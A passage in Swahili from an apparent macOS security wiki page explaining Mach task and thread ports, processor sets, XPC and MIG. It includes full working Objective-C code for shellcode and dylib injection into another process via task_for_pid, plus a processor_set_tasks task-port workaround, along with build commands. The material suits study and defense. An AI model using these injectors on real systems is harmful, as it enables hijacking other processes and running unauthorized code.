Kutoka [hapa](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[task-self send right]: Port inayotumiwa kudhibiti task hii. Inatumiwa kutuma ujumbe unaoathiri task. Hii ndiyo port inayorejeshwa na **mach_task_self (tazama Task Ports hapa chini)**.
- **TASK_BOOTSTRAP_PORT**\[bootstrap send right]: Bootstrap port ya task. Inatumiwa kutuma ujumbe wa kuomba kurejeshwa kwa port za huduma nyingine za mfumo.
- **TASK_HOST_NAME_PORT**\[host-self send right]: Port inayotumiwa kuomba taarifa kuhusu host inayojumuisha task. Hii ndiyo port inayorejeshwa na **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[ledger send right]: Port inayotaja chanzo ambacho task hii hupata kumbukumbu yake ya kernel ya wired.
- **TASK_PAGED_LEDGER_PORT**\[ledger send right]: Port inayotaja chanzo ambacho task hii hupata kumbukumbu yake chaguomsingi inayosimamiwa.

### <span class="translation-source-anchor" id="task-ports"></span>Port za Task

Hapo awali Mach haikuwa na “processes”; ilikuwa na “tasks”, ambazo zilichukuliwa zaidi kuwa kama kontena za threads. Mach ilipounganishwa na BSD, **kila task ilihusishwa na process ya BSD**. Kwa hiyo, kila process ya BSD ina taarifa inazohitaji ili kuwa process, na kila task ya Mach pia ina utendaji wake wa ndani (isipokuwa pid 0, ambayo haipo na ambayo ni `kernel_task`).

Kuna functions mbili zinazohusiana na hili ambazo zinavutia sana:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Pata SEND right ya task port ya task inayohusishwa na ile iliyobainishwa na `pid`, na uipe `target_task_port` iliyoonyeshwa (ambayo kwa kawaida ni task inayopiga function na ambayo imetumia `mach_task_self()`, lakini inaweza kuwa SEND port ya task tofauti.)
- `pid_for_task(task, &pid)`: Ukipewa SEND right ya task, tafuta PID ambayo task hiyo inahusishwa nayo.

Ili kufanya vitendo ndani ya task, task ilihitaji `SEND` right kwake yenyewe kwa kuita `mach_task_self()` (inayotumia `task_self_trap` (28)). Kwa ruhusa hii, task inaweza kufanya vitendo kadhaa kama:

- `task_threads`: Pata SEND right za task port zote za threads za task
- `task_info`: Pata taarifa kuhusu task
- `task_suspend/resume`: Sitisha au endeleza task
- `task_[get/set]_special_port`
- `thread_create`: Unda thread
- `task_[get/set]_state`: Dhibiti hali ya task
- na mengine zaidi yanaweza kupatikana katika [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Kumbuka kwamba ukiwa na SEND right ya task port ya **task tofauti**, inawezekana kufanya vitendo hivyo kwenye task tofauti.

Zaidi ya hayo, task port pia ndiyo port ya **`vm_map`**, ambayo humruhusu anayeita **kusoma na kubadilisha kumbukumbu** ndani ya task kwa functions kama `vm_read()` na `vm_write()`. Hii inamaanisha kuwa task yenye SEND rights za task port ya task nyingine inaweza **kuingiza msimbo kwenye task hiyo**.

Kumbuka kwamba kwa sababu **kernel pia ni task**, mtu akifanikiwa kupata **ruhusa za SEND** za **`kernel_task`**, ataweza kufanya kernel itekeleze chochote (jailbreaks).

- Ita `mach_task_self()` ili **kupata jina** la port hii kwa task inayopiga function. Port hii **hurithiwa** tu kupitia **`exec()`**; task mpya iliyoundwa kwa `fork()` hupata task port mpya (kama hali maalumu, task pia hupata task port mpya baada ya `exec()`katika binary ya suid). Njia pekee ya kuanzisha task na kupata port yake ni kufanya ["port swap dance"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) huku ukifanya `fork()`.
- Haya ndiyo masharti ya kufikia port (kutoka `macos_task_policy` katika binary `AppleMobileFileIntegrity`):
  - Ikiwa app ina **`com.apple.security.get-task-allow` entitlement**, processes za **mtumiaji yuleyule zinaweza kufikia task port** (kwa kawaida huongezwa na Xcode kwa ajili ya debugging). Mchakato wa **notarization** hautairuhusu katika matoleo ya uzalishaji.
  - Apps zenye **`com.apple.system-task-ports`** entitlement zinaweza kupata **task port ya process yoyote**, isipokuwa kernel. Katika matoleo ya zamani iliitwa **`task_for_pid-allow`**. Hii hutolewa kwa programu za Apple pekee.
  - **Root anaweza kufikia task ports** za programu ambazo **hazija**undwa kwa kutumia runtime iliyo **hardened** (na ambazo hazitoki Apple).

**Task name port:** Toleo lisilohitaji upendeleo la _task port_. Inarejelea task, lakini hairuhusu kuidhibiti. Kitu pekee kinachoonekana kupatikana kupitia port hii ni `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Port za Thread

Threads pia zina port zinazohusishwa nazo, ambazo zinaonekana kutoka kwenye task inayoita **`task_threads`** na kutoka kwenye processor kupitia `processor_set_threads`. SEND right ya thread port inaruhusu kutumia function kutoka subsystem ya `thread_act`, kama:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Thread yoyote inaweza kupata port hii kwa kuita **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Kuingiza Shellcode kwenye thread kupitia Task port

Unaweza kupata shellcode kutoka:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Kompaili** programu iliyotangulia na ongeza **entitlements** ili uweze kuingiza msimbo kwa kutumia mtumiaji yuleyule (la sivyo utahitaji kutumia **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Ili hili lifanye kazi kwenye iOS, unahitaji entitlement `dynamic-codesigning` ili uweze kufanya kumbukumbu inayoweza kuandikwa iweze kutekelezwa.

### <span class="translation-source-anchor" id="dylib-injection-katika-thread-kupitia-task-port"></span><span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Uingizaji wa Dylib kwenye uzi kupitia port ya Task

Katika macOS, **nyuzi** zinaweza kubadilishwa kupitia **Mach** au kwa kutumia **API ya posix `pthread`**. Uzi tuliounda katika uingizaji uliotangulia uliundwa kwa kutumia API ya Mach, kwa hivyo **hauendani na posix**.

Iliwezekana **kuingiza shellcode rahisi** ili kutekeleza amri kwa sababu **haikuhitaji kufanya kazi na API zinazofuata kiwango cha posix**, bali na Mach pekee. **Uingizaji changamani zaidi** ungehitaji **uzi** huo pia **uendane na posix**.

Kwa hiyo, ili **kuboresha uzi**, unapaswa kuita **`pthread_create_from_mach_thread`**, ambayo **itaunda pthread halali**. Kisha pthread hii mpya inaweza **kuita dlopen** ili **kupakia dylib** kutoka kwenye mfumo; hivyo, badala ya kuandika shellcode mpya ili kufanya vitendo tofauti, inawezekana kupakia maktaba maalumu.<sup>[[2]](#references)</sup>

Unaweza kupata **mifano ya dylib** katika (kwa mfano, ile inayotengeneza logi ambayo unaweza kisha kuisikiliza):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Kuteka Thread kupitia Task port <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Katika mbinu hii, thread ya process inatekwa:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Kugundua Udungaji kupitia Task Port

Kuita `task_for_pid` au `thread_create_*` huongeza kaunta katika struct task ya kernel, ambayo inaweza kufikiwa kutoka user mode kwa kuita task_info(task, TASK_EXTMOD_INFO, ...)

## Exception Ports

Exception inapotokea kwenye thread, hutumwa kwenye exception port iliyoteuliwa kwa thread hiyo. Ikiwa thread haiishughulikii, hutumwa kwenye task exception ports. Ikiwa task haiishughulikii, hutumwa kwenye host port inayosimamiwa na launchd (ambako itapokelewa). Huu huitwa uchunguzi wa awali wa exception.

Kumbuka kwamba, mwishowe, ikiwa ripoti haitashughulikiwa ipasavyo, kwa kawaida itaishia kushughulikiwa na daemon ya ReportCrash. Hata hivyo, inawezekana kwa thread nyingine katika task hiyohiyo kushughulikia exception; hivyo ndivyo zana za kuripoti kuanguka kwa programu kama `PLCreashReporter` hufanya.

## <span class="translation-source-anchor" id="other-objects"></span>Objekti Nyingine

### <span class="translation-source-anchor" id="clock"></span>Saa

Mtumiaji yeyote anaweza kufikia taarifa kuhusu saa, lakini ili kuweka muda au kubadilisha mipangilio mingine ni lazima awe root.

Ili kupata taarifa, inawezekana kuita functions kutoka subsystem ya `clock` kama vile: `clock_get_time`, `clock_get_attributtes` au `clock_alarm`\
Ili kubadilisha thamani, subsystem ya `clock_priv` inaweza kutumiwa pamoja na functions kama `clock_set_time` na `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Processors na Processor Set

API za processor huruhusu udhibiti wa logical processor moja kupitia functions kama vile `processor_start`, `processor_exit`, `processor_info`, na `processor_get_assignment`.

Zaidi ya hayo, API za **processor set** hutoa njia ya kuweka processors kadhaa katika kundi moja. Inawezekana kupata processor set ya chaguo-msingi kwa kuita **`processor_set_default`**.\
Hizi ni baadhi ya API zinazofaa kwa kuingiliana na processor set:

- `processor_set_statistics`
- `processor_set_tasks`: Hurejesha array ya send rights kwa tasks zote zilizo ndani ya processor set
- `processor_set_threads`: Hurejesha array ya send rights kwa threads zote zilizo ndani ya processor set
- `processor_set_stack_usage`
- `processor_set_info`

Kama ilivyotajwa katika [**chapisho hili**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), hapo awali hii iliwezesha kukwepa ulinzi uliotajwa awali ili kupata task ports za processes nyingine na kuzidhibiti kwa kuita **`processor_set_tasks`** na kupata host port kwenye kila process.<sup>[[10]](#references)</sup>\
Siku hizi unahitaji kuwa root ili kutumia function hiyo, na inalindwa, kwa hiyo utaweza kupata ports hizi kwenye processes zisizolindwa pekee.<sup>[[10]](#references)</sup>

Unaweza kuijaribu kwa kutumia:

<details>

<summary><strong>msimbo wa processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Taarifa za Msingi

XPC, kifupi cha XNU (kernel inayotumiwa na macOS) inter-Process Communication, ni mfumo wa **mawasiliano kati ya michakato** kwenye macOS na iOS. XPC hutoa utaratibu wa kufanya **miito ya mbinu iliyo salama na isiyosubiri majibu kati ya michakato tofauti** kwenye mfumo. Ni sehemu ya mfumo wa usalama wa Apple, inayowezesha **kuunda programu ambazo haki zake zimetenganishwa** ambapo kila **kipengele** huendeshwa kikiwa na **ruhusa zinazokihitajika tu** kufanya kazi yake, na hivyo kupunguza madhara yanayoweza kusababishwa na mchakato uliodukuliwa.

Kwa maelezo zaidi kuhusu jinsi **mawasiliano haya yanavyofanya kazi** na jinsi **yanavyoweza kuwa na udhaifu**, angalia:


{{#ref}}
macos-xpc/
{{#endref}}

## MIG - Mach Interface Generator

MIG iliundwa ili **kurahisisha mchakato wa kuandika msimbo wa Mach IPC**. Hii ni kwa sababu sehemu kubwa ya kazi ya kuandika RPC huhusisha hatua zilezile (kufungasha hoja, kutuma ujumbe, kufungua data kwenye seva...).

MIC kimsingi **hutengeneza msimbo unaohitajika** ili seva na mteja wawasiliane kwa kutumia ufafanuzi fulani (katika IDL -Interface Definition language-). Hata kama msimbo uliotengenezwa haujapangwa vizuri, msanidi programu atahitaji tu kuuingiza na msimbo wake utakuwa rahisi zaidi kuliko hapo awali.

Kwa maelezo zaidi, angalia:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

